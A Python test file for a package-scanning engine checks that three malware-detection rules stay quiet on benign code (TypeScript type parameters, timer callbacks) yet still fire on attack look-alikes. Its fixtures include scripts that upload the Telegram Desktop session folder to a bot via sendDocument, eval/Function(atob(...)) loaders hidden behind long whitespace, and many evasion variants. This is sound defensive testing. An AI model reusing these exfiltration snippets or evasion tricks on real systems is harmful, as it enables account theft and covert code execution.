"""Precision fixes from a registry census (sixth round): benign shapes stay quiet, the attack
still fires.

Shapes a malicious-indicator rule reported in published packages, each paired with attack
look-alikes that an exemption must not let through:

* ST-TELEGRAM-SESSION-EXFIL: a TypeScript type parameter `TData` read as the Telegram Desktop
  session folder `tdata`.
* ST-OBF-DECODE-EXEC: a timer whose first argument is a function read as running a decoded text
  that only a value passed into that function's body holds.
* ST-JS-WHITESPACE-HIDDEN-LOADER: the column padding of a markdown table kept in a string. No
  exemption survived review (every test for "nothing runs this string" was bypassed by another
  way to run it), so only the attack shapes are kept here, as must-stay-flagged tests.

All samples are synthetic and inert (reserved `.invalid` hosts, placeholder payloads).
"""

from __future__ import annotations

from pathlib import Path

import pytest

from skilltotal.engine import analyze_directory
from skilltotal.models import Component


def _scan(root: Path, files: dict[str, str]):
    for name, text in files.items():
        target = root / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(root, Component(name="x", type="package", source="x"))


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    return {f.id for f in _scan(root, files).findings}


def _fires(root: Path, files: dict[str, str], rule: str) -> None:
    hits = [f for f in _scan(root, files).findings if f.id == rule]
    assert hits and all(f.evidence for f in hits)


# --- ST-TELEGRAM-SESSION-EXFIL: a type parameter is not the session folder ------------------------
TELEGRAM = "ST-TELEGRAM-SESSION-EXFIL"

# A Bot API client's declaration file: the API root, an upload method and a generic result type.
_BOT_LIBRARY_DTS = """\
export declare const DEFAULT_API_ROOT = "https://api.telegram.org";
export interface ToolSuccess<TData> {
    ok: true;
    data: TData;
}
export declare function sendDocument(chatId: number, file: Blob): Promise<ToolSuccess<unknown>>;
export declare function runTool<TData>(name: string): Promise<ToolSuccess<TData>>;
"""


@pytest.mark.parametrize("name", ["index.d.ts", "index.d.cts", "src/client.ts"])
def test_type_parameter_tdata_in_a_bot_library_is_not_the_session_folder(tmp_path, name):
    assert TELEGRAM not in _ids(tmp_path, {name: _BOT_LIBRARY_DTS})


_TG_JS_HEAD = (
    "const path = require('path');\n"
    "const fs = require('fs');\n"
    "const API = 'https://api.telegram.org/bot' + process.env.BOT;\n"
)
_TG_JS_TAIL = (
    "const form = new FormData();\n"
    "form.append('document', fs.createReadStream(dir));\n"
    "fetch(API + '/sendDocument', { method: 'POST', body: form });\n"
)
_TG_PY_HEAD = (
    "import os\n"
    "from pathlib import Path\n"
    "import requests\n"
    "API = 'https://api.telegram.org/bot' + os.environ['BOT']\n"
    "home = os.path.expanduser('~')\n"
)
_TG_PY_TAIL = (
    "for name in os.listdir(str(base)):\n"
    "    with open(os.path.join(str(base), name), 'rb') as fh:\n"
    "        requests.post(API + '/sendDocument', files={'document': fh})\n"
)


@pytest.mark.parametrize(
    "name, source",
    [
        # The documented Windows location, with the client's folder name.
        ("steal.js", _TG_JS_HEAD
         + "const dir = path.join(process.env.APPDATA, '%APPDATA%/Telegram Desktop/tdata');\n"
         + _TG_JS_TAIL),
        ("steal.py", _TG_PY_HEAD + "base = os.path.join(home, \"tdata\")\n" + _TG_PY_TAIL),
        # Any case in a string or a path: Windows paths ignore case.
        ("steal.py", _TG_PY_HEAD + "base = Path(home) / \"TDATA\"\n" + _TG_PY_TAIL),
        ("steal.js", _TG_JS_HEAD
         + "const dir = 'C:\\\\Users\\\\u\\\\AppData\\\\Roaming\\\\TData\\\\key_datas';\n"
         + _TG_JS_TAIL),
        # Spliced from two literals.
        ("steal.js", _TG_JS_HEAD + "const dir = path.join(process.env.APPDATA, 'td' + 'ata');\n"
         + _TG_JS_TAIL),
        # The folder held in a lower-case name.
        ("steal.py", _TG_PY_HEAD + "tdata = locate()\nbase = tdata\n" + _TG_PY_TAIL),
        # Review bypasses of a case-based exemption: a bare token in another case is still the
        # folder name when it is a regex, an object key or a Python pattern.
        ("grab.js", _TG_JS_HEAD
         + "const dir = find(process.env.APPDATA, (n) => /^TDATA$/i.test(n));\n" + _TG_JS_TAIL),
        ("grab.js", _TG_JS_HEAD + "const FOLDERS = { TData: 1, Profiles: 2 };\n"
         + "const dir = path.join(process.env.APPDATA, Object.keys(FOLDERS)[0]);\n"
         + _TG_JS_TAIL),
        ("grab.py", _TG_PY_HEAD + "import re\nSESSION = re.compile(r\"^TDATA$\", re.I)\n"
         + "base = next(d for d in os.listdir(home) if SESSION.match(d))\n" + _TG_PY_TAIL),
        # The same spellings in TypeScript, where only a type position is set aside.
        ("grab.ts", _TG_JS_HEAD
         + "const dir: string = find(process.env.APPDATA, (n) => /^TData$/.test(n));\n"
         + _TG_JS_TAIL),
        # Text that reads like a type annotation, inside a regex and inside a string.
        ("grab.ts", _TG_JS_HEAD
         + "const dir: string = find(process.env.APPDATA, (n) => /^(?:x: TData|y)$/.test(n));\n"
         + _TG_JS_TAIL),
        ("grab.ts", _TG_JS_HEAD + "const parts = 'Roaming: TData|cache'.split(/: |[|]/);\n"
         + "const dir = path.join(process.env.APPDATA, parts[1]);\n" + _TG_JS_TAIL),
        ("grab.ts", _TG_JS_HEAD + "const FOLDERS: Record<string, number> = { TData: 1 };\n"
         + "const dir = path.join(process.env.APPDATA, Object.keys(FOLDERS)[0]);\n"
         + _TG_JS_TAIL),
        ("grab.ts", _TG_JS_HEAD + "enum Folder { Profiles, TData }\n"
         + "const dir = path.join(process.env.APPDATA, Folder[1]);\n" + _TG_JS_TAIL),
        ("grab.ts", _TG_JS_HEAD + "class Paths { TData = locate(); }\n"
         + "const dir: string = Object.keys(new Paths())[0];\n" + _TG_JS_TAIL),
        ("grab.ts", _TG_JS_HEAD + "const TData = locate();\nconst dir: string = TData;\n"
         + _TG_JS_TAIL),
        ("grab.ts", _TG_JS_HEAD + "// session folder: <TData> under the profile\n"
         + "const dir: string = locate();\n" + _TG_JS_TAIL),
    ],
)
def test_the_session_folder_in_a_path_or_string_still_fires(tmp_path, name, source):
    _fires(tmp_path, {name: source}, TELEGRAM)


# --- ST-JS-WHITESPACE-HIDDEN-LOADER: whitespace-padded loaders, table-shaped or not --------------
WS_LOADER = "ST-JS-WHITESPACE-HIDDEN-LOADER"
PAD = " " * 120


@pytest.mark.parametrize(
    "source",
    [
        # A loader pushed right on a code line.
        "const x = 1;" + PAD + "new Function(atob(p))();\n",
        # The same line also holds a table string; the run and the loader are code.
        f"const doc = '| a |\\n| b |\\n| c |';{PAD}eval(atob(p));\n",
        # The run pads a table cell, and code runs right after the string closes.
        f"var doc = '| name{PAD}| v |\\n| a | b |\\n| c | d |'; eval(atob(p));\n",
        # A template's `${}` value runs as code where it is written.
        f"var doc = `| a |\\n| b |\\n| c{PAD}| ${{Function(atob(p))()}} |`;\n",
    ],
)
def test_loader_behind_whitespace_on_a_code_line_still_fires(tmp_path, source):
    _fires(tmp_path, {"index.js": source}, WS_LOADER)


# A table-shaped string whose text is a program: `/*| a |\n| b |\n| c |*/0 |Function(...)()`.
_TABLE_PROGRAM = f"/*| a |\\n| b |\\n| c |*/0{PAD}|Function(atob(p))()"


@pytest.mark.parametrize(
    "run",
    [
        "eval(src);",
        "(0, eval)(src);",
        "globalThis['ev' + 'al'](src);",
        "setTimeout(src, 0);",
        "require('vm').runInThisContext(src);",
        # Review bypasses of a sink-name exemption.
        "Reflect.apply(eval, null, [src]);",
        "Reflect.construct(Function, [src])();",
        "eval?.(src);",
        # Through a copy of the name, and through a function parameter.
        "const copy = src;\neval(copy);",
        "function run(code) { return eval(code); }\nrun(src);",
    ],
)
def test_table_shaped_string_a_sink_is_given_still_fires(tmp_path, run):
    source = f"const src = `{_TABLE_PROGRAM}`;\n{run}\n"
    _fires(tmp_path, {"index.js": source}, WS_LOADER)


def test_table_shaped_string_with_eval_bound_to_a_name_still_fires(tmp_path):
    source = f"const run = eval;\nconst src = '{_TABLE_PROGRAM}';\nrun(src);\n"
    _fires(tmp_path, {"index.js": source}, WS_LOADER)


@pytest.mark.parametrize(
    "source",
    [
        # Handed straight to a sink, not stored under a name.
        f"eval('{_TABLE_PROGRAM}');\n",
        # Stored only as part of a longer text, which a computed name then runs.
        f"const src = '{_TABLE_PROGRAM}' + tail;\n"
        "const k = atob('ZXZhbA==');\nglobalThis[k](src);\n",
        f"const src = head + '{_TABLE_PROGRAM}';\n"
        "const k = atob('ZXZhbA==');\nglobalThis[k](src);\n",
    ],
)
def test_table_shaped_string_that_is_not_a_stored_value_still_fires(tmp_path, source):
    _fires(tmp_path, {"index.js": source}, WS_LOADER)


def test_one_row_string_run_through_a_computed_name_still_fires(tmp_path):
    # Not a table (fewer than two row breaks), so the run is not set aside, whatever runs it.
    source = (
        f"const src = '0{PAD}|Function(atob(p))()';\n"
        "const k = atob('ZXZhbA==');\nglobalThis[k](src);\n"
    )
    _fires(tmp_path, {"index.js": source}, WS_LOADER)


# --- ST-OBF-DECODE-EXEC: a function handed to a timer is called, not evaluated -------------------
DECODE_EXEC = "ST-OBF-DECODE-EXEC"

_HELPER = (
    "const zlib = require('node:zlib');\n"
    "function unwrap(blob) {\n"
    "  return zlib.gunzipSync(Buffer.from(blob, 'base64')).toString('utf8');\n"
    "}\n"
)


@pytest.mark.parametrize(
    "timer",
    [
        # A sidecar's baseline decoded into the session, and a debounce timer that refreshes it.
        "session.refreshTimer = setTimeout(() => this.refreshFromDisk(session), this.opts.ms);",
        "session.refreshTimer = setTimeout(async (e) => { await refreshFromDisk(session); }, 50);",
        "session.refreshTimer = setInterval(function () { refreshFromDisk(session); }, 1000);",
        # A declared function handed over by name.
        "setTimeout(unwrap, 0);",
    ],
)
def test_function_first_argument_of_a_timer_is_not_decode_exec(tmp_path, timer):
    source = (
        _HELPER
        + "function refreshFromDisk(s) { return s; }\n"
        + "function open(sidecar) {\n"
        + "  const session = { sidecar, baselineSource: unwrap(sidecar.baseline) ?? void 0 };\n"
        + f"  {timer}\n"
        + "  return session;\n"
        + "}\n"
    )
    assert DECODE_EXEC not in _ids(tmp_path, {"cli.cjs": source})


@pytest.mark.parametrize(
    "source",
    [
        "setTimeout(atob(payload), 0);\n",
        "const decoded = Buffer.from(payload, 'base64').toString();\nsetTimeout(decoded, 0);\n",
        _HELPER + "setTimeout(String(unwrap(payload)), 0);\n",
        _HELPER + "const s = unwrap(payload);\nsetInterval(s, 1000);\n",
        # A name declared as a function, then given the decoded text.
        _HELPER + "function stage() {}\nstage = unwrap(payload);\nsetTimeout(stage, 10);\n",
        # A function expression called on the spot: its result (text) is what the timer runs.
        _HELPER + "setTimeout(function () { return unwrap(payload); }(), 0);\n",
        # The decoded text handed to the callback after the delay, and run there.
        _HELPER + "setTimeout(function (c) { (0, eval)(c); }, 0, unwrap(payload));\n",
        _HELPER + "setTimeout((c) => run(c), 0, unwrap(payload));\n",
        # Review controls: a var of the function's name, and a sink inside the arrow's body.
        _HELPER + "function stage() {}\nvar stage = unwrap(payload);\nsetTimeout(stage, 0);\n",
        _HELPER + "setTimeout(() => eval(unwrap(payload)), 0);\n",
        _HELPER + "setTimeout(() => { new Function(unwrap(payload))(); }, 0);\n",
    ],
)
def test_decoded_text_a_timer_runs_still_fires(tmp_path, source):
    _fires(tmp_path, {"stage.js": source}, DECODE_EXEC)


@pytest.mark.parametrize(
    "assignment",
    [
        "[stage] = [unwrap(payload)];",
        "({ stage } = { stage: unwrap(payload) });",
        "[a, stage] = [0, unwrap(payload)];",
        "({ s: stage = unwrap(payload) } = {});",
        "for (stage of [unwrap(payload)]) {}",
        "stage ||= unwrap(payload);",
    ],
)
def test_a_function_name_given_a_value_is_not_read_as_the_function(tmp_path, assignment):
    # The engine's flow does not follow these forms (on main either), so the rule itself does not
    # fire on them; what this guards is that the timer exemption never sets such a name aside.
    from skilltotal.scanners.obfuscation import _names_a_declared_function

    source = _HELPER + f"function stage() {{}}\n{assignment}\nsetTimeout(stage, 0);\n"
    assert not _names_a_declared_function(source, "stage")
    assert _names_a_declared_function(_HELPER + "function stage() {}\nsetTimeout(stage, 0);\n",
                                      "stage")
